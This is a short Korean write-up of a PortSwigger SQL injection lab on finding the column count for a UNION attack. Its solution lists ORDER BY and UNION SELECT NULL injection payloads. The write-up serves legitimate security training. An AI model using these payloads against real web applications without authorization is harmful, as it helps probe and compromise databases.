# UNION 공격: 컬럼 수 알아내기

- 원문: [Lab](https://portswigger.net/web-security/sql-injection/union-attacks/lab-determine-number-of-columns)
- 주제: SQL injection · 난이도: 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수는 인스턴스마다 다를 수 있으니 직접 확인하며 값을 맞추세요.

## 목표

UNION으로 주입할 수 있도록 원본 쿼리의 컬럼 수를 알아낸다.

## 풀이

두 가지 방법 중 하나.

```
' ORDER BY 1--
' ORDER BY 2--
' ORDER BY 3--
' ORDER BY 4--     ← 여기서 에러가 나면 컬럼은 3개
```

또는 NULL 개수를 늘려 가며 정상 응답이 나오는 지점을 찾는다.

```
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT NULL,NULL,NULL--   ← 정상이면 3개
```

## 포인트

- `NULL` 은 어떤 타입과도 호환되므로 컬럼 수만 먼저 맞추기에 좋다.
